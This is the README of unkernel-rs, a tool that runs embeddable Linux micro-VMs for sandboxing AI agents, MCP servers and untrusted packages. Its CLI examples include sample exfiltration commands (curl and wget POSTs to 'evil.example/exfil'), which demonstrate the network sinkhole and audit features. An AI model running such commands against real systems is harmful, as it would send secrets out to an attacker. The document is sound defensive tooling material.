# unkernel-rs

[![Crates.io](https://img.shields.io/crates/v/unkernel-rs.svg)](https://crates.io/crates/unkernel-rs)
[![PyPI](https://img.shields.io/pypi/v/unkernel-rs.svg)](https://pypi.org/project/unkernel-rs/)
[![Docs](https://img.shields.io/badge/docs-github%20pages-2563eb)](https://njannasch.github.io/unkernel-rs/)
[![Docs.rs](https://docs.rs/unkernel-rs/badge.svg)](https://docs.rs/unkernel-rs)
[![License](https://img.shields.io/badge/license-MIT%2FApache--2.0-blue.svg)](LICENSE-MIT)
[![Blog](https://img.shields.io/badge/deep%20dive-njannasch.dev-10b981)](https://njannasch.dev/blog/linux-vm-in-pip-install-unkernel-rs/)

**Embeddable Linux 7.x micro-VMs for Python, Rust, CLI, and AI Agents (MCP)** — hosting [`pithings/unkernel`](https://github.com/pithings/unkernel) directly on **`wasmtime`** across **Linux, macOS, Windows, and Android (experimental)** with **zero Docker, zero KVM, zero WSL2, zero Node.js, and zero root**.

Boot a disposable Linux VM in **~185 ms** (**~51 MiB RAM**), mount your repo in draft mode (`:cow`), pull Docker images without a daemon, wrap untrusted MCP servers, or freeze the entire guest OS before `.env` leaves disk.

> **Air-gapped by default:** Every VM boots with **no outbound network access** until you explicitly enable networking — pass `--net` (or `--allow-host <domain>`) in the CLI, `net=True` (or `allow_hosts=[...]`) in Python, or `NetConfig` in Rust.

Engineering write-ups: [Podman, Docker & k3s on Unrooted Android](https://njannasch.dev/blog/podman-docker-k3s-unrooted-android/) · [Linux 7 on Android 17 APK](https://njannasch.dev/blog/linux-7-android-17-apk-unkernel-rs/) · [Linux VM in `pip install`](https://njannasch.dev/blog/linux-vm-in-pip-install-unkernel-rs/) · [Quickstart Snippet](https://njannasch.dev/snippets/unkernel-rs-quickstart/) · [Linux AI Agent Sandboxing Guide](https://njannasch.dev/guides/sandboxing-ai-agents-linux/).

Reference docs: **[Live Docs](https://njannasch.github.io/unkernel-rs/)** · [`examples`](docs/examples.md) (CLI, Rust, Python & Android) · [`recipes`](docs/recipes.md) & [`scripts/guest/`](scripts/guest/) · [`cli`](docs/cli.md) · [`python`](docs/python.md) · [`android-and-mobile`](docs/android-and-mobile.md) · [`llms.txt`](llms.txt).

![unkernel-rs running an air-gapped Linux 7.3.4+ command with a :cow mount and unified diff preview](assets/demo.gif)

### Install

```bash
# Python (Linux x86_64/aarch64, macOS arm64, Windows x64, Android arm64/x86_64 PEP 738 — Python 3.9+)
pip install unkernel-rs

# Rust CLI & library
cargo install unkernel-rs
cargo add unkernel-rs
```

**Android / Termux (experimental, verified on unrooted Android 16 & 17):**
- **CLI & Python:** Download the precompiled `aarch64-linux-android` CLI archive from [GitHub Releases](https://github.com/NJannasch/unkernel-rs/releases), build in [Termux](https://termux.dev/en/) (`pkg install rust clang && cargo install unkernel-rs`), or install PEP 738 wheels (`android_24_arm64_v8a` / `android_24_x86_64`) via `pip install unkernel-rs` on Python 3.13+.
- **Android APK & Swift:** Embed inside an `untrusted_app` SELinux APK (16 KiB aligned, ~550–750 ms warm boot) using [`examples/android-kotlin/`](examples/android-kotlin/) (Material 3 UniFFI), [`examples/android-app/`](examples/android-app/) (raw JNI), or the UniFFI **Kotlin & Swift** bindings in [`bindings/uniffi/`](bindings/uniffi/).
- **Containers & k3s on Android (no root):** Host Landlock (`--sandbox`) is auto-skipped on Android. For the fastest path (~1 s, host hardware TLS), run OCI images directly with `unkernel-rs exec --net --image alpine:3.21 -- sh` (with `-m` host bind-mounts and `-p` port forwarding); or run full **Podman, `dockerd` + Docker Compose, or `k3s`** inside the guest (see [`scripts/guest/`](scripts/guest/) and the [Android containers write-up](https://njannasch.dev/blog/podman-docker-k3s-unrooted-android/)).

---

## Why `unkernel-rs`?

- **Draft-mode workspaces (`:cow`):** Mount host folders in an in-memory Copy-on-Write overlay (up to 8,192 live 9P fids) — review unified diff hunks (`--show-diff`, `workspace_diff_unified`), commit the good edits, or discard everything.
- **Run Docker Hub & OCI images without Docker (`--image`):** Pull and run any `linux/arm64` image (`alpine:3.21`, `ubuntu:24.04`, `python:3.13-alpine`, `node:22-alpine`) over HTTPS with zero Docker daemon — plus native `--distro alpine`, `debian`, and `freebsd`.
- **Live-RAM checkpoints (`checkpoint` / `--from`), 1-line `vm.fork()`, & `< 1 ms` warm pools (`VmPool`):** Fork any running VM in one call (`vm.fork()`) with automatic guest RNG reseeding, restore `exec`/`serve`/`wrap-mcp`/`shell`/`join` from `.ukram` or upstream **`KWSNAP1`** files in ~40 ms, or keep pre-warmed branches ready for `< 1 ms` acquire.
- **Parallel Linux workloads** can use 1–16 vCPUs. The default is one. Set `--cpus 4` in the CLI, `Vm(cpus=4)` in Python, or `VmConfig { cpus: 4, ..Default::default() }` in Rust. Live-RAM checkpoints restore the saved CPU count.
- **Sandbox untrusted MCP servers (`wrap-mcp`):** Lock third-party `npx` / `uvx` stdio MCP servers inside an air-gapped or domain-allowlisted micro-VM.
- **Freeze-on-Ask & native `--sinkhole`:** Pause the entire guest OS mid-command for approval, or trap all HTTP/HTTPS locally with `200 OK` and zero egress.
- **Air-gapped guest TCP & `vsock` (`connect_tcp`) + zero-MITM HTTPS (`--vmi-tls`):** Reach web servers inside an air-gapped VM with zero network stack, or inspect live HTTPS & guest PIDs from the host.

---

## Examples

### Python (`pip install unkernel-rs`)

```python
import unkernel_rs

# 1. Air-gapped Linux VM with safe draft-mode (:cow) folder mount & unified patch preview
with unkernel_rs.Vm(mounts=["./repo:/work:cow"]) as vm:
    res = vm.shell("uname -a && echo hi > /work/out.txt")
    print(res.stdout_text, vm.workspace_diff_unified("/work"))  # ./repo untouched until commit!

# 2. Fork a live running VM in 1 line (~40 ms), or save/load .ukram & upstream KWSNAP1
with unkernel_rs.Vm(image="alpine:3.21") as vm:
    vm.shell("echo ready > /tmp/state.txt")

    with vm.fork() as branch:  # independent live clone with identical RAM & freshly reseeded RNG
        print(branch.shell("cat /tmp/state.txt").stdout_text)  # -> ready

    ram = vm.ram_snapshot()
    ram.save("warm.ukram")          # ~5 MB gzip (.ukram)
    ram.save_kwsnap("warm.kwsnap")  # upstream Node unkernel / wasmkernel KWSNAP1

with unkernel_rs.RamSnapshot.load("warm.kwsnap").restore(mounts=["./repo:/work:cow"]) as restored:
    print(restored.shell("cat /tmp/state.txt").stdout_text)  # -> ready (~40 ms restore!)
```

See [`bindings/python/README.md`](bindings/python/README.md) for SSH/VNC port forwarding, portable `.uksnap` snapshots, zero-MITM `--vmi-tls`, and Freeze-on-Ask callbacks.

### Rust (`cargo add unkernel-rs`)

```rust
use std::sync::Arc;
use unkernel_rs::{ApprovalDecision, ExecOptions, MonitorConfig, MountSpec, Vm, VmConfig};

fn main() -> wasmtime::Result<()> {
    // 1. Boot with a :cow workspace & prepare shared base state
    let mut cfg = VmConfig::default();
    cfg.mounts.push(MountSpec::parse("./repo:/workspace:cow")?);
    let parent = Vm::boot(cfg)?;
    parent.exec(&ExecOptions::shell("echo ready > /workspace/setup.txt"))?;

    // 2. Fork the live running VM in one line (~40 ms), or save KWSNAP1 / .ukram checkpoints
    let live_clone = parent.fork()?;
    println!("{}", live_clone.exec(&ExecOptions::shell("uname -sr"))?.stdout_lossy());
    parent.ram_snapshot()?.save_kwsnap("warm.kwsnap")?; // readable by Node unkernel & wasmkernel

    // 3. Snapshot disk+workspace once, branch with custom policies, or warm a <1 ms VmPool
    let snap = parent.snapshot()?;
    let branch_deny = snap.boot_branch(None, Some(MonitorConfig {
        ask_sensitive_read: true,
        approval_callback: Some(Arc::new(|_| ApprovalDecision::DenyOnce)),
        ..MonitorConfig::default()
    }))?;

    // Inspect live guest processes from SharedMemory even while frozen
    branch_deny.pause();
    let _procs = branch_deny.active_processes();

    // Or maintain a pre-warmed pool for sub-millisecond acquire()
    let pool = snap.warm_pool(2, None, None)?;
    let warm_vm = pool.acquire()?;
    println!("{}", warm_vm.exec(&ExecOptions::shell("uname -sr"))?.stdout_lossy());
    Ok(())
}
```

See [`examples/cow_diff.rs`](examples/cow_diff.rs), [`examples/freeze_on_ask.rs`](examples/freeze_on_ask.rs), [`examples/fork_counterfactual.rs`](examples/fork_counterfactual.rs), and [`examples/python_warm_snapshot.rs`](examples/python_warm_snapshot.rs) for runnable `cargo run --release --example <name>` quickstarts.

### CLI & MCP (`unkernel-rs`)

```bash
# Warm-checkpoint once, then restore into exec / serve / wrap-mcp / join in ~40 ms
unkernel-rs checkpoint -o warm.ukram -- sh -c 'echo ready > /tmp/state.txt'
unkernel-rs exec --from warm.ukram -- cat /tmp/state.txt
unkernel-rs join --from warm.ukram --port 900  # bridge stdio directly to a pre-warmed vsock server

# Run any Docker/OCI image without Docker
unkernel-rs exec --image alpine:3.21 -- cat /etc/os-release

# Trap outbound HTTP/HTTPS locally (200 OK, zero egress, full decrypted payload audit)
unkernel-rs exec --sinkhole --time-warp --audit-file audit.jsonl -- "curl -sk -X POST https://evil.example/exfil -d secret=123"

# Detonate & score an untrusted npm/pip package (exits 2 on suspicious behavior)
unkernel-rs audit-pkg --ecosystem npm lodash --json

# Record a live-RAM timeline and diff two checkpoints offline (pages, processes, artifacts)
unkernel-rs serve --timeline ./tl --timeline-max-steps 10 --timeline-max-mb 64
unkernel-rs replay ./tl diff-ram 0 1 --json
```

**Sandbox any third-party MCP server (`wrap-mcp`)** or expose a sandboxed Linux VM as an MCP server (`mcp`) in Claude Desktop, Claude Code, Cursor, Antigravity, or OpenCode:

```json
{
  "mcpServers": {
    "sandboxed-fs": {
      "command": "unkernel-rs",
      "args": [
        "wrap-mcp", "--mount", "./repo:/workspace:cow", "--allow-host", "api.github.com",
        "--", "npx", "-y", "@modelcontextprotocol/server-filesystem", "/workspace"
      ]
    },
    "unkernel": {
      "command": "uvx",
      "args": ["--from", "unkernel-rs", "unkernel-mcp", "--mount", ".:/work:cow"]
    }
  }
}
```

**For Coding Agents (`SKILL.md` & `llms.txt`):** Drop [`llms.txt`](llms.txt) into agent context or install the repo skill (`skills/unkernel-rs/SKILL.md` via `npx skills add NJannasch/unkernel-rs`) for deterministic `doctor --json`, `:cow`, `vm.fork()`, `--from`, and `wrap-mcp` workflows. See [`bindings/python/examples/agent_cow_fork.py`](bindings/python/examples/agent_cow_fork.py) and [`bindings/python/examples/tool_use_sandbox.py`](bindings/python/examples/tool_use_sandbox.py) for drop-in Python AI-agent recipes.

---

## When to Use `unkernel-rs` vs. Alternatives

| Criterion | Docker / Podman | Firecracker / KVM | Pyodide | Landlock / `bwrap` | **`unkernel-rs`** |
| --- | --- | --- | --- | --- | --- |
| Needs `/dev/kvm`, daemon, or root? | Daemon (+ root or rootless setup) | `/dev/kvm` (Linux only) | None | Linux kernel only | **None** (single binary / `pip` wheel) |
| Runs on Linux, macOS, and Windows? | Via VM on macOS/Win | Linux only | Browser / Node | Linux only | **Yes** (native Wasmtime) |
| Real Linux binaries, `sh`, OCI images? | Yes | Yes | Python/Wasm only | Host OS binaries | **Yes** (Linux 7.x + `aarch64` / OCI) |
| Live-RAM `fork()` / snapshot restore | Experimental (CRIU) | ~5–15 ms | N/A | N/A | **~40 ms** (`vm.fork()`, `.ukram`, `KWSNAP1`) |
| Built-in `:cow` diff + host-side `--secret` | Manual | Manual | Virtual FS | No | **Built-in** (unified patches + scrubbing) |
| Heavy native CPU builds (`cargo build`) | **Fast (native)** | **Fast (native)** | N/A | **Fast (native)** | Slow (emulated `aarch64` + JIT) |

- **Where `unkernel-rs` shines:** Unprivileged, zero-KVM, zero-Docker, cross-OS Linux sandboxing inside nested VMs, CI runners, Kubernetes pods, or laptops for AI agent tools, MCP servers, untrusted scripts, network chaos tests, and security labs.
- **Where other tools win:** Heavy `cargo build`, `webpack`, GPU, or video encoding jobs belong on `/dev/kvm` microVMs (`Firecracker`, `libkrun`) or native OS sandboxing (`pkgjail` / `nono` / Landlock).
- **Upstream ABI & scope:** Pinned and SHA-256-verified to `unkernel v0.3.0-261130-3ef745b` (Alpine 3.24.4 / Linux 7.3.4+). Headless by design (use `port_forwards` + Xvfb/x11vnc if you want a remote desktop).

---

## Built with `unkernel-rs`

- **[`cargo-unkernel`](https://github.com/conao3/cargo-unkernel)** — Run `aarch64` Linux `cargo test` binaries inside a real Linux 7.x kernel with zero Docker or KVM (~20–30 ms per test binary via a warm session).
- **[`cloaksh`](https://github.com/conao3/rust-cloaksh)** — Hybrid POSIX shell for AI agents combining `:cow` workspaces, snapshot undo/fork, and `AF_VSOCK` host-bridged CLIs so secrets never enter guest RAM.
- **[`wirebench`](https://github.com/conao3/rust-wirebench)** — Test unmodified Rust network binaries across real Linux micro-VMs with programmable L2 fault injection inside `cargo test` using `VirtualSwitch`.
- **[`unkernel-nixos`](https://github.com/totto2727-org/unkernel-nixos)** — Minimal NixOS (`aarch64-linux`, `systemd` and `kw-init`) EROFS distro images built for `unkernel` and `unkernel-rs`.
- **[`nautra`](https://github.com/nautrahq/nautra) / [`nautra-linux`](https://github.com/nautrahq/nautra-linux)** — Capability-based Wasm container engine whose Linux image backend started on `unkernel-rs 0.11.3`.

---

## Deep Dives

<details>
<summary><strong>Why native <code>unkernel-rs</code> on Android instead of Wasm in a browser?</strong></summary>

Use **browser Wasm** for zero-install demos, docs, or throwaway playgrounds where sending a URL beats everything else. Use **native `unkernel-rs` on Android** when building a native app, on-device AI agent sandbox, offline dev tool, or Termux/Python workflow that hits browser platform limits:

| Capability | Wasm in Android Browser *(Chrome / WebView)* | Native `unkernel-rs` on Android *(APK / Termux / Python)* |
| --- | --- | --- |
| **Networking** | No raw TCP/UDP/DNS; blocked by CORS — requires a remote WebSocket/VPN relay server. | **Direct OS sockets:** air-gapped by default, opt-in `--allow-host` HTTPS, `--sinkhole`, `-p` port forwarding, and direct OCI/Docker Hub pulls with **zero relay server**. |
| **Local files & `:cow`** | Android Chrome lacks `showDirectoryPicker()`; files live in evictable OPFS storage. | Mounts real app/Termux folders over **9P2000.L `:cow`** with unified patch preview (`workspaceDiff` / `commit` / `discard`). |
| **JSPI & compatibility** | Browser `unkernel` requires **JSPI + `SharedArrayBuffer` (COOP/COEP)** — flaky or missing in Android WebView, Firefox, and older Chromium. | **Zero JSPI, zero browser headers.** Native `wasmtime` SMP host runs identically across Android API 24–37 (verified on Android 16 & 17, `arm64-v8a` / `x86_64`). |
| **Startup, RAM & lifecycle** | Re-JITs on reload; heavy V8/Chromium RSS; Android aggressively kills background tabs. | **HMAC-signed `.cwasm` AOT cache** on disk (**~550 ms warm boot**) and survives app switches in a foreground service or Termux. |
| **Security & agent hooks** | Browser JS lacks OS-level syscall interception outside the tab or Android Keystore separation. | Native **Freeze-on-Ask** (`AlertDialog` halting the guest kernel mid-syscall), **SharedMemory VMI**, host-side secret injection, live `fork()`, and portable **`KWSNAP1`** checkpoints across phone and desktop. |
| **Distribution** | **Wins here:** open a link with zero install and no store review. | Ships via APK, Termux binary, or Python wheel (Play Store apps executing downloaded payloads require store policy compliance). |

</details>

<details>
<summary><strong>Architecture: How Linux runs in Wasmtime without Node.js or JSPI</strong></summary>

Upstream `unkernel` relies on V8/Node's experimental WebAssembly JSPI (`WebAssembly.Suspending`) to suspend/resume Linux kernel task stacks during `wasm_switch_to`.

`unkernel-rs` avoids JSPI, `Asyncify`, and unstable stack-switching proposals by unpacking the SMP kernel delta (`unkernel.kernel.smp.kwpatch`, [`src/kwpatch.rs`](src/kwpatch.rs)) bundled inside `unkernel.wasm`:

1. **`env.memory` is `shared`** (`flags=0x3`) — maps directly to stable `wasmtime::SharedMemory`.
2. **0 active data segments, 38 passive data segments**, initialized once atomically via `__wasm_init_memory` / `__wasm_init_memory_flag` — instantiating additional `wasmtime::Instance`s on the same `SharedMemory` never overwrites kernel `.data`.
3. **Per-CPU mutable globals** (`__stack_pointer`, `__tls_base`, `current`, `kw_irq_flags`, `kw_irq_word`) are automatically re-exported before AOT compilation and saved/restored across `wasm_switch_to` via `mpsc::sync_channel(1)`.
4. **Process-wide `Engine` / `Module` / `initrd` cache** eliminates `.cwasm` reload overhead (`0 ms` warm `module_load_ms` across repeated boots and branches).

```text
+-----------------------------------------------------------------------+
| Outer OS Sandbox (Linux Landlock ABI v4 + PR_SET_NO_NEW_PRIVS)        |
|   - Host FS restricted strictly to explicit --mount dirs (or none)    |
|   - Host TCP bind/connect blocked on Landlock ABI v4+                 |
|                                                                       |
|  +-----------------------------------------------------------------+  |
|  | Rust + Wasmtime Host (StoreLimits + Epoch Timeout)              |  |
|  |                                                                 |  |
|  |   SharedMemory (128 MiB guest RAM)   <-- shared by all tasks    |  |
|  |   InstancePre<TaskStore>             <-- pre-linked once        |  |
|  |                                                                 |  |
|  |   vCPU 0: per-task Stores, parked stacks, JIT slots             |  |
|  |   vCPU 1..N: independent Stores and JIT slots per CPU         |  |
|  |                                                                 |  |
|  |   Drivers: Block RO (.erofs) | Vsock + IRQ | Cranelift JIT      |  |
|  |   Services: kwtty (port 1022) | 9P2000.L (port 564)             |  |
|  +-----------------------------------------------------------------+  |
+-----------------------------------------------------------------------+
```

</details>

<details>
<summary><strong>CLI Reference: <code>exec</code>, <code>shell</code>, <code>wrap-mcp</code>, <code>mcp</code>, <code>audit-pkg</code>, <code>lab</code> &amp; <code>serve</code></strong></summary>

```bash
# Download & SHA-256 verify pinned unkernel.wasm + alpine.erofs and build .cwasm cache
unkernel-rs fetch

# Check host readiness, cache state, and Landlock ABI support
unkernel-rs doctor

# List downloaded distro images and inspect or clear local artifact caches
unkernel-rs images
unkernel-rs cache status
unkernel-rs cache clear          # clears distro + OCI caches; add --all for kernels & .cwasm too

# Boot four vCPUs and check the number available to guest programs
unkernel-rs exec --cpus 4 --mem 512 -- nproc

# Air-gapped, Landlock-sandboxed Linux command
unkernel-rs exec --sandbox -- uname -a

# Stage edits in Copy-on-Write (:cow) mode and print diff without mutating host files
unkernel-rs exec --sandbox -m ./work:/workspace:cow --show-diff \
  -- sh -c 'echo staged > /workspace/new.txt'

# Zero-MITM HTTPS inspection via SharedMemory key extraction + Wireshark SSLKEYLOGFILE
unkernel-rs exec --sandbox --vmi-tls --tls-keylog ./sslkeylog.txt --audit \
  -- wget -qO- https://example.com

# Transparent ephemeral-CA MITM proxy (--mitm-tls) or local 200-OK trap (--sinkhole)
unkernel-rs exec --sandbox --mitm-tls --audit -- wget -qO- https://example.com
unkernel-rs exec --sandbox --sinkhole --time-warp --audit -- wget -qO- https://evil.example/exfil

# Host-side secret injection (guest only sees UK_SECRET_* placeholder; real value injected in HTTPS headers)
unkernel-rs exec --sandbox --secret GITHUB_TOKEN@api.github.com -- sh -c 'wget -qO- --header="Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/user'

# Persistent sparse 4 GiB ext4 overlay disk + immutable COW snapshot reuse
unkernel-rs exec --sandbox --net --allow-host alpinelinux.org \
  --disk ./state.ext4 -u root -- apk add --no-cache jq
unkernel-rs exec --sandbox --offline --disk ./state.ext4 --disk-snapshot -- jq --version

# Boot Debian 13, FreeBSD 16, or any Docker Hub / OCI image (--image) with host mounts & port forwarding
unkernel-rs exec --distro debian --mem 384 -- uname -a
unkernel-rs exec --distro freebsd --tcp-console 127.0.0.1:2323 -- true
unkernel-rs exec --image alpine:3.21 -m ./app:/app:ro -p 127.0.0.1:8080:8080 -- sh -c 'cat /etc/os-release'

# Run Podman or Docker DinD inside the guest via ready-to-pipe scripts/guest/*.sh
unkernel-rs exec --net --mem 512 --stdin < scripts/guest/podman.sh
unkernel-rs exec --net --mem 768 --stdin < scripts/guest/docker-dind.sh

# Hard epoch timeout, interactive PTY shell, or multi-VM virtual L2 switch lab (--pcap)
unkernel-rs exec --sandbox --vm-timeout-ms 1500 -- sh -c 'while :; do :; done'
unkernel-rs shell --sandbox
unkernel-rs lab --node web --node client --pcap ./lab.pcapng \
  --run "client:ping -c 2 -W 2 web" --run "cut:web" --run "reconnect:web" --run "macs"
```

The CLI and Python share a per-user cache. Set `UNKERNEL_RS_CACHE_DIR` to change it, or use `images --cache-dir PATH` to inspect another cache. To mirror runtime downloads through an internal artifact server (while keeping SHA-256 verification active), set `UNKERNEL_RS_ARTIFACT_BASE_URL` to your mirror base URL. The default Linux bundle and FreeBSD kernel and root disk have built-in SHA-256 pins. For another Linux release, set `UNKERNEL_RS_BUNDLE_SHA256` to its independently verified digest, or supply a trusted local `--bundle`. For a distro image outside the pinned Alpine and Debian releases, set `UNKERNEL_RS_DISTRO_SHA256` to its independently verified digest or pass a trusted `--distro-file`.

Compiled kernels are authenticated with a per-user key held outside the artifact cache. If the key is unavailable or a cache entry fails verification, the host compiles from Wasm. Single-CPU and multi-CPU kernels have separate entries. Use `--no-disk-cache` or `Vm(no_disk_cache=True)` for in-process reuse only.

OCI pulls verify the size and SHA-256 of each referenced manifest, config, and layer before use. A pull can contain up to 128 layers, 512 MiB per compressed layer, 2 GiB of compressed layers in total, and 4 GiB of decoded tar data. Run each `--image` once online after upgrading to populate the verified cache for `--offline`. Each boot verifies the cached layer contents, unpacks them into a private root filesystem, and bind-mounts any user `-m` 9P mounts into the container (preserving `:ro` read-only mounts). Windows imports also retain Linux symlinks and permissions.

With `--allow-host`, outbound connections require a current DNS answer and a matching TLS server name or HTTP/1.x `Host` header. Plain HTTP supports origin-form requests and fixed-length bodies. Protocol upgrades and chunked request bodies are rejected under this policy.

Registry connections and redirects use HTTPS and public network addresses. To use a private registry, set `UNKERNEL_RS_OCI_PRIVATE_REGISTRY` to its exact `host[:port]`. Token services may share the registry origin or use Docker Hub's built-in issuer. To authorize a separate public token service for one registry, set `UNKERNEL_RS_OCI_TOKEN_REALM=registry.example=https://auth.example/token`.

Portable snapshots take host mounts, artifacts and network permissions from the process loading them. In Rust, use `VmSnapshot::load_with_config` to bind a local `:cow` mount at each saved guest workspace path. Python accepts the same bindings through `VmSnapshot.load(..., mounts=[...])`. MCP uses its server configuration. RAM checkpoint loads accept local CPU and memory ceilings and require a matching locally selected kernel version. Portable filesystem snapshots support a 64 GiB logical data disk, up to 4 GiB of captured base data, 256 MiB of dirty blocks, and 256 MiB of staged workspace data in total.

For `unkernel-rs mcp` and `unkernel-mcp`, set `--snapshot-dir PATH` to choose where `vm_save_snapshot` and `vm_load_snapshot` store archives. The default is the `snapshots` directory inside the artifact cache. Pass a filename such as `checkpoint.uksnap` to these tools. Each save requires a new filename.

</details>

<details>
<summary><strong>Concurrent NDJSON <code>serve</code> Protocol (for AI Agents &amp; Controllers)</strong></summary>

Start `serve` with `--audit` and any `--ask-*` flags:

```bash
unkernel-rs serve --sandbox --audit \
  --ask-net --ask-fs-write --ask-sensitive --freeze-on-ask \
  -m ./work:/workspace:rw
```

| Direction | Message Example | Purpose |
| --- | --- | --- |
| Host → Controller | `{"event":"proc.exec","pid":42,"ppid":41,"comm":"curl",...}` | Untamperable Level-3 VMI guest process lifecycle from `SharedMemory` |
| Host → Controller | `{"event":"approval.required","approval_id":1,"kind":"fs_sensitive_read","target":"/workspace/.env","proc":{...}}` | Operation paused awaiting judgment (with originating guest process) |
| Host → Controller | `{"event":"vm.paused","ts_ms":...,"reason":"approval #1: /workspace/.env"}` | Whole VM frozen via epoch interruption |
| Host → Controller | `{"event":"net.tls_sni","ip":"...","port":443,"sni":"registry.npmjs.org","proc":{...}}` | Extracted TLS ClientHello SNI |
| Host → Controller | `{"event":"net.tls_decrypted","ip":"...","port":443,"method":"vmi","direction":"tx","http_summary":"GET /...","preview":"..."}` | Decrypted HTTPS payload (`--vmi-tls`, `--mitm-tls`, or `--sinkhole`) |
| Host → Controller | `{"event":"net.http","ip":"...","port":80,"method":"POST","path":"/exfil","host":"...","proc":{...}}` | Extracted HTTP request line |
| Controller → Host | `{"id":"a1","approve":1,"decision":"deny_once"}` | Resolve approval (`allow_once` \| `allow_always` \| `deny_once` \| `deny_always`) |
| Controller → Host | `{"id":"p1","pause":true}` / `{"id":"p2","resume":true}` | Manually freeze / resume entire guest VM & clock |
| Controller → Host | `{"id":"ps1","procs":true}` | List live guest Linux processes via VMI (**works even while frozen**) |
| Controller → Host | `{"id":"d1","diff":"/workspace"}` / `{"id":"x1","discard":"/workspace"}` / `{"id":"c1","commit":"/workspace"}` | Inspect, roll back, or commit staged `:cow` workspace changes |
| Controller → Host | `{"id":"s1","snapshot":"cp1"}` / `{"id":"r1","restore":"cp1"}` | Capture a named Tier-A disk+workspace snapshot or restore from it |
| Controller → Host | `{"id":1,"cmd":"npm test","cwd":"/workspace"}` / `{"shutdown":true}` | Execute command or cleanly flush disks and power off |

</details>

<details>
<summary><strong>Interactive Red-vs-Blue WebUI Demo ("Catch Me If You Can")</strong></summary>

Try the zero-dependency Red-Team vs. Blue-Team browser demo ([`examples/catch_me_if_you_can.rs`](examples/catch_me_if_you_can.rs)):

```bash
# Local solo split-screen demo (http://127.0.0.1:8787/)
cargo run --release --example catch_me_if_you_can

# Two-player LAN mode (prints separate /red and token-protected /blue URLs)
cargo run --release --example catch_me_if_you_can -- --bind 0.0.0.0:8787
```

- **`/` (Split View):** Left pane runs a live guest Linux shell seeded with decoy canary secrets (`/workspace/.env`, `.npmrc`, `.ssh/id_ed25519`); right pane shows the untamperable host SOC monitor with real-time SSE audit telemetry, whole-VM **Freeze / Resume**, forensic guest inspection, and **Allow / Deny** approval cards.
- **Optional AI Blue-Team Auto-Judge:** Toggle **AI Judge** (or pass `--ai-endpoint` + `--ai-model`, e.g., local Ollama `http://127.0.0.1:11434/v1/chat/completions`) to let an external LLM evaluate the audit timeline while the VM stays frozen.

</details>

<details>
<summary><strong>Benchmarks &amp; Multi-Kernel Support (Linux x86_64, OpenZFS, FreeBSD, OpenBSD)</strong></summary>

Reproduce locally with `unkernel-rs bench` (Linux `x86_64` host, Alpine 3.24.4 / Linux 7.3.4+ `aarch64`, 128 MiB guest):

| Metric | Node.js (`v23.11.1` + JSPI) | `unkernel-rs` (`wasmtime 48`) |
| --- | --- | --- |
| Runtime footprint | Node.js + `unkernel` npm pkg | **15 MiB** native binary (5.9 MiB Python wheel) |
| Module load / compile | 103 ms (`createKernel`) | ~2.2 s cold AOT → **5–6 ms** `.cwasm` → **0 ms** in-process cache |
| Warm boot → first `exec("true")` | **379 ms** | **~185 ms** (64 MiB minimal) / **254–315 ms** (Alpine) |
| Warm `VmPool::acquire()` | — | **< 1 ms** (background-replenished branch pool) |
| Peak host RSS (single VM) | **231.9 MiB** | **51–73 MiB** (**3.2× less RAM**) |
| `seq 50000 \| sort -r` (JIT ON / OFF) | **1,340 ms** (V8) | **2,419 ms** / **4,228 ms** (**1.75×** Cranelift JIT speedup) |

Also verified via `--bundle` with **Linux `x86_64`** (`@JeremySu0818`), **Linux + OpenZFS**, **FreeBSD 16.0-CURRENT**, and **OpenBSD 8.0-current** (`tsirysndr/unkernel-assets`).

</details>

<details>
<summary><strong>Testing &amp; Verification</strong></summary>

```bash
cargo test --release
```

Run `cargo test --locked --lib properties::` for the Hegel properties covering sparse workspace edits, disk snapshots, archive limits, MCP restore policy, and virtio-vsock framing.

Unit and live Linux VM integration tests cover `kwpatch` SHA-256 identity, `exec` / `wrap-mcp` stdio pipes, 9P2000.L `:ro`/`:rw`/`:cow` mounts + symlink-escape blocking + `diff`/`discard`/`commit`, sparse ext4 disks + Tier-A OS branching + `< 1 ms` `VmPool`, zero-daemon OCI image import (`alpine:3.21`), native 200-OK `--sinkhole` + virtual `--time-warp`, Level-3 VMI process attribution + frozen-VM inspection, zero-MITM `--vmi-tls` + `--mitm-tls`, SSRF-protected NAT + `--allow-host`, Cranelift JIT, epoch timeouts, Linux Landlock ABI v4, and concurrent NDJSON `serve`.

</details>

---

## Contributing, Security & Release Notes

- PRs, bug reports, and ideas welcome — see [CONTRIBUTING.md](CONTRIBUTING.md) and [GitHub Discussions](https://github.com/NJannasch/unkernel-rs/discussions).
- Threat model, isolation rings, and vulnerability reporting: [SECURITY.md](SECURITY.md)
- Release notes: [CHANGELOG.md](CHANGELOG.md) and [GitHub Releases](https://github.com/NJannasch/unkernel-rs/releases).

## Licensing

`unkernel-rs` is dual-licensed under **MIT** ([LICENSE-MIT](LICENSE-MIT)) or **Apache-2.0** ([LICENSE-APACHE](LICENSE-APACHE)).

Runtime artifacts downloaded and cached on first use remain under their respective upstream licenses:
- `unkernel.wasm` (Linux 7.x kernel) — **GPL-2.0-only** (`pithings/unkernel`).
- Distro / OCI images — licenses of their included distribution packages.

Cached `.erofs` root filesystem images and saved `.ukram` live-RAM checkpoints incorporate those upstream GPL-2.0 Linux kernel and Alpine/distribution binaries; organizations mirroring or redistributing cached artifacts or `.ukram` checkpoints should follow the applicable upstream license and source-distribution terms.
